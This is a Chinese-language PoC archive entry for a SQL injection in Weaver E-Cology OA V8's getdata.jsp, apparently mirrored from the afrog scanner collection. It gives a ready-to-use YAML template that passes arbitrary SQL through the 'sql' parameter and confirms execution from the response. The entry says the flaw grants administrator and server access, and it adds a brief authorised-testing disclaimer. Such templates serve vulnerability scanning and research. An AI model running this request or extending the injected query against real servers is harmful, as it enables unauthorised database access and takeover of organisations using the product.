---
title: 'e-cology-v8-sqli: 泛微OA E-Cology getdata.jsp SQL注入漏洞'
cve: ''
severity: 高危
type: ''
vendor: weaver
product: E-Cology
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/e-cology-v8-sqli.yaml
biupoc_url: https://poc.biu.life/ti/E43LqXSqWVW8vL3exeU2TUOhc4w0c-fTlYLFCwcYTc4eLHb5BTMdVWVTDC95boVwNoedwXbBXEpF6Xuny3iuRqZhNZ1W5UKTpzRLWBff5efyqRz4OXE
references:
- https://www.cnblogs.com/pursue-security/p/17677247.html
- https://www.saury.net/1301.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEOA-E-Cology-Getdata.jsp%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://peiqi.wgpsec.org/wiki/oa/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEOA%20E-Cology%20getdata.jsp%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.html
- https://cn-sec.com/archives/1444794.html
- https://www.hackjie.com/docs/3328.html
- https://github.com/9tliea/fanwei_scan
- https://blog.csdn.net/maverickpig/article/details/122649016
---

# e-cology-v8-sqli: 泛微OA E-Cology getdata.jsp SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/E43LqXSqWVW8vL3exeU2TUOhc4w0c-fTlYLFCwcYTc4eLHb5BTMdVWVTDC95boVwNoedwXbBXEpF6Xuny3iuRqZhNZ1W5UKTpzRLWBff5efyqRz4OXE) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：E-Cology
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

泛微OA V8 存在SQL注入漏洞，攻击者可以通过漏洞获取管理员权限和服务器权限 app="泛微-协同办公OA"

## PoC

```yaml
id: e-cology-v8-sqli

info:
  name: 泛微OA E-Cology getdata.jsp SQL注入漏洞
  author: Print1n
  severity: critical
  description: |-
    泛微OA V8 存在SQL注入漏洞，攻击者可以通过漏洞获取管理员权限和服务器权限 app="泛微-协同办公OA"
  tags: ecology,sqli
  created: 2023/06/23

set:
  r1: randomInt(1000, 9999)
  r2: randomInt(1000, 9999)
rules:
  r0:
    request:
      method: GET
      path: /js/hrm/getdata.jsp?cmd=getSelectAllId&sql=select+{{r1}}*{{r2}}+as+id
    expression: response.status == 200 && response.body.bcontains(bytes(string(r1 * r2)))
expression: r0()
```

独立文件：[`pocs/2025/2025_e-cology-v8-sqli-泛微oa-e-cology-getdata-jsp-sql注入漏洞.yaml`](../../pocs/2025/2025_e-cology-v8-sqli-泛微oa-e-cology-getdata-jsp-sql注入漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/e-cology-v8-sqli.yaml
- https://www.cnblogs.com/pursue-security/p/17677247.html
- https://www.saury.net/1301.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEOA-E-Cology-Getdata.jsp%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://peiqi.wgpsec.org/wiki/oa/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEOA%20E-Cology%20getdata.jsp%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.html
- https://cn-sec.com/archives/1444794.html
- https://www.hackjie.com/docs/3328.html
- https://github.com/9tliea/fanwei_scan
- https://blog.csdn.net/maverickpig/article/details/122649016
